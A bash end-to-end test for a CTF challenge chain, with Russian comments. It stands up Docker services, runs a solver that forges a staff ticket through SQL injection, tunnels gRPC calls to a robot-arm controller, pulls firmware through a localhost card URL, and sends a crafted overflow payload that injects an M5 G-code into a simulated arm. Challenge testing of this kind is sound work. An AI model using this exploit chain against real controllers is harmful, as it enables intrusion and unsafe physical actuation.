#!/usr/bin/env bash
# Интеграционный e2e: полный стек L5 → L6 → НАШ L7 (controllerd + armd-sim).
#
#   l5 desk ── kid SQLi ── forged staff ticket   (solver/l5_forge.py)
#   l6 tunnel: grpcurl → connect → UDP/ARQ → proxy → dst
#   core = НАШ controllerd (reflection, GetStatus, SetJobAnnotation)
#   armd-sim вместо реальной руки
#
# Проверки:
#   gate: без тикета отказ; visitor у ядра отказ; staff + dst → ядро
#   reflection сквозь туннель листит controller.v1.*
#   GetStatus сквозь туннель возвращает живые значения армд-сима
#   ЭКСПЛОЙТ: SetJobAnnotation(поза+M5) сквозь туннель → BTN в логах сима
set -euo pipefail

HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/.." && pwd)"
L6="$ROOT/services/l6"
NET=ctfcup-l7e2e
BIN="$L6/bin"
WORK="$BIN/e2e-work"
mkdir -p "$WORK"

die() { echo "[-] $*" >&2; exit 1; }
trap 'echo "[-] EXIT at line $LINENO (status $?)" >&2' EXIT
docker info >/dev/null 2>&1 || die "docker daemon down"

cleanup() {
  docker rm -f e2e-l5 e2e-l6 e2e-dummy e2e-l7core e2e-player e2e-armdsim >/dev/null 2>&1 || true
  docker network rm "$NET" >/dev/null 2>&1 || true
}
trap cleanup EXIT
docker network create "$NET" >/dev/null 2>&1 || true

echo "[*] build"
(cd "$ROOT/services/l5" && CGO_ENABLED=0 GOOS=linux GOARCH="$(docker version --format '{{.Server.Arch}}')" go build -o "$BIN/l5desk" ./cmd/l5)
(cd "$ROOT/services/l6" && CGO_ENABLED=0 GOOS=linux GOARCH="$(docker version --format '{{.Server.Arch}}')" go build -o "$BIN/l6" ./cmd/l6)
(cd "$ROOT/services/l6" && CGO_ENABLED=0 GOOS=linux GOARCH="$(docker version --format '{{.Server.Arch}}')" go build -o "$BIN/dummy" ./dummy)
(cd "$ROOT/services/l7" && docker build -q -t ctfcup/l7 . >/dev/null)

echo "[*] прошивка: бинарь из образа → strip-debug → gzip → части по 64КБ"
cid="$(docker create ctfcup/l7 true)"
docker cp "$cid:/usr/local/bin/controllerd" "$WORK/controllerd" >/dev/null
docker rm "$cid" >/dev/null
objcopy --strip-debug "$WORK/controllerd" "$WORK/controllerd.fw"
gzip -9 -c "$WORK/controllerd.fw" > "$WORK/controllerd.fw.gz"
FW_SHA="$(sha256sum "$WORK/controllerd.fw" | cut -d' ' -f1)"
mkdir -p "$ROOT/services/l7/www/archive/fw"
rm -f "$ROOT/services/l7/www/archive/fw"/*
split -b 64K -d -a 2 "$WORK/controllerd.fw.gz" "$ROOT/services/l7/www/archive/fw/controllerd.fw.gz.part-"
echo "      частей: $(ls "$ROOT/services/l7/www/archive/fw" | wc -l)"

if ! docker image inspect ctfcup-e2e-player >/dev/null 2>&1; then
  docker build -q -t ctfcup-e2e-player - >"$WORK/build.log" 2>&1 <<'EOF' || { cat "$WORK/build.log"; die "player image build failed"; }
FROM golang:1.26-alpine
RUN go install github.com/fullstorydev/grpcurl/cmd/grpcurl@latest
ENV PATH=$PATH:/go/bin
EOF
fi

echo "[*] challenge network"
docker run -d --name e2e-armdsim --network "$NET" --network-alias armd-sim \
  -v "$ROOT/sim:/sim:ro" python:3-alpine \
  python3 /sim/armd_sim.py --port 9000 >/dev/null
docker run -d --name e2e-l7core --network "$NET" --network-alias core --network-alias l7 \
  -v "$ROOT/services/l7/www:/srv/www:ro" \
  -e CTRL_ARM_ADDR=armd-sim:9000 -e CTRL_LISTEN=0.0.0.0:50051 \
  ctfcup/l7 >/dev/null
docker run -d --name e2e-l5    --network "$NET" --network-alias l5 \
  -v "$BIN:/ctf:ro" -e FLAG_L5=ctfcup{layer5} alpine /ctf/l5desk >/dev/null
docker run -d --name e2e-l6    --network "$NET" --network-alias l6 \
  -v "$BIN:/ctf:ro" -e L6_BACKEND=dummy:50051 -e L6_DESK=l5:7777 \
  alpine /ctf/l6 proxy >/dev/null
sleep 1

echo "[*] l5: forged staff ticket"
FORGE_OUT="$(docker run --rm --network "$NET" -v "$ROOT/solver:/solve:ro" \
  python:3-alpine python3 /solve/l5_forge.py l5 7777)"
STAFF="$(echo "$FORGE_OUT" | sed -n 's/^\[+\] FORGED: //p')"
VISITOR="$(echo "$FORGE_OUT" | sed -n 's/^\[\*\] VISITOR: //p')"
[ -n "$STAFF" ] || die "no staff ticket"
[ -n "$VISITOR" ] || die "no visitor ticket"

echo "[*] player machine: connect client + grpcurl"
docker run -d --name e2e-player --network "$NET" \
  -v "$BIN:/ctf:ro" -v "$ROOT/public/l7:/handout:ro" \
  ctfcup-e2e-player sh -c "/ctf/l6 connect l6:7778 --listen 127.0.0.1:50051" >/dev/null
sleep 1

g() { docker exec e2e-player grpcurl -plaintext "$@"; }

echo "[*] gate: без тикета отказ"
if g 127.0.0.1:50051 list >/dev/null 2>"$WORK/err"; then
  die "call without a ticket should fail"
fi
grep -q "ticket required" "$WORK/err" || { cat "$WORK/err"; die "want 'ticket required'"; }

echo "[*] visitor у ядра — отказ гейтом"
if g -H "x-ticket: $VISITOR" -H "dst: core:50051" \
     -d '{}' 127.0.0.1:50051 controller.v1.Controller/GetStatus >/dev/null 2>"$WORK/err"; then
  die "visitor at the core should be rejected"
fi
grep -q "visitor tickets are not valid at the core" "$WORK/err" || { cat "$WORK/err"; die "want the pointed gate error"; }

echo "[*] reflection сквозь туннель (staff + dst) — листит НАШ сервис"
LIST="$(g -H "x-ticket: $STAFF" -H "dst: core:50051" 127.0.0.1:50051 list)"
echo "$LIST" | sed 's/^/      /'
echo "$LIST" | grep -q "controller.v1.Controller" || die "reflection: no controller.v1.Controller"
echo "$LIST" | grep -q "controller.v1.maint.MaintenanceApi" || die "reflection: no hidden MaintenanceApi"

echo "[*] GetStatus сквозь туннель"
ST="$(g -H "x-ticket: $STAFF" -H "dst: core:50051" \
  -import-path /handout -proto controller.proto \
  -d '{}' 127.0.0.1:50051 controller.v1.Controller/GetStatus)"
echo "      $ST"
echo "$ST" | grep -qE "claw_percent|clawPercent" || die "GetStatus failed"

echo "[*] прошивка сквозь туннель: листинг + все части + sha256"
LISTING="$(g -H "x-ticket: $STAFF" -H "dst: core:50051" \
  -import-path /handout -proto controller.proto \
  -d "{\"card_url\": \"http://localhost:8000/archive/fw/\"}" \
  127.0.0.1:50051 controller.v1.Controller/LoadJobCard)" || die "листинг архива не отдался: $LISTING"
LIST_HTML="$(echo "$LISTING" | python3 -c 'import base64,json,sys; sys.stdout.buffer.write(base64.b64decode(json.load(sys.stdin)["raw"]))')"
echo "$LIST_HTML" > "$WORK/listing.html"
PARTS="$(echo "$LIST_HTML" | grep -o 'controllerd\.fw\.gz\.part-[0-9]*' | sort -u || true)"
[ -n "$PARTS" ] || die "listing without parts: $(head -c 300 "$WORK/listing.html" 2>/dev/null || echo empty)"
echo "      частей: $(echo "$PARTS" | wc -l)"
FW_B64=""
for part in $PARTS; do
  P="$(g -H "x-ticket: $STAFF" -H "dst: core:50051" \
    -import-path /handout -proto controller.proto \
    -d "{\"card_url\": \"http://localhost:8000/archive/fw/$part\"}" \
    127.0.0.1:50051 controller.v1.Controller/LoadJobCard)"
  # надёжный разбор JSON-ответа (sed на mac/BSD базовых utils роняет
  # длинные base64-строки и многострочный pretty-print)
  echo "$P" | python3 -c 'import base64, json, sys
sys.stdout.buffer.write(base64.b64decode(json.load(sys.stdin)["raw"]))' \
    >> "$WORK/parts.bin" || die "часть $part не разобралась: $(echo "$P" | head -c 200)"
done
gunzip -c "$WORK/parts.bin" > "$WORK/controllerd.via-tunnel" 2>/dev/null
GOT_SHA="$(sha256sum "$WORK/controllerd.via-tunnel" | cut -d' ' -f1)"
[ "$GOT_SHA" = "$FW_SHA" ] || { echo "[-] sha mismatch: $GOT_SHA vs $FW_SHA"; die "прошивка повреждена при передаче"; }
echo "      sha256 ok: $GOT_SHA"

echo "[*] ЭКСПЛОЙТ сквозь туннель: SetJobAnnotation(поза+M5)"
PAYLOAD_B64="$(python3 -c 'import base64, struct; card=b"G90\nG0 X10 A10 Z10 Y10\nG4 P300\nM5\n"; payload=card.ljust(64,b"\x00")+struct.pack("<Q",len(card)); print(base64.b64encode(payload).decode())')"
job_id=$((RANDOM))
g -H "x-ticket: $STAFF" -H "dst: core:50051" \
  -d "{\"job_id\": $job_id, \"gcode\": \"RzQgUDEwCg==\"}" \
  127.0.0.1:50051 controller.v1.Controller/SubmitJob >/dev/null
RESP="$(g -H "x-ticket: $STAFF" -H "dst: core:50051" \
  -d "{\"job_id\": $job_id, \"note\": \"$PAYLOAD_B64\"}" \
  127.0.0.1:50051 controller.v1.maint.MaintenanceApi/SetJobAnnotation)"
echo "      $RESP"
echo "$RESP" | grep -q '"ok": true' || die "SetJobAnnotation failed"

echo "[*] GetStatus после эксплойта"
ST="$(g -H "x-ticket: $STAFF" -H "dst: core:50051" \
  -import-path /handout -proto controller.proto \
  -d '{}' 127.0.0.1:50051 controller.v1.Controller/GetStatus)"
echo "      $ST"
if echo "$ST" | grep -q "claw_percent"; then
  die "claw должен быть 0 — поле отсутствует в ответе, значит не закрыт"
fi
docker logs e2e-armdsim 2>&1 | grep -q "BTN" || die "armd-sim: нет маркера BTN (M5 не дошёл)"
echo "      armd-sim: [BTN] подтверждён"

echo
echo "[+] e2e-l7 OK: staff ticket → туннель → ядро → переполнение → M5"
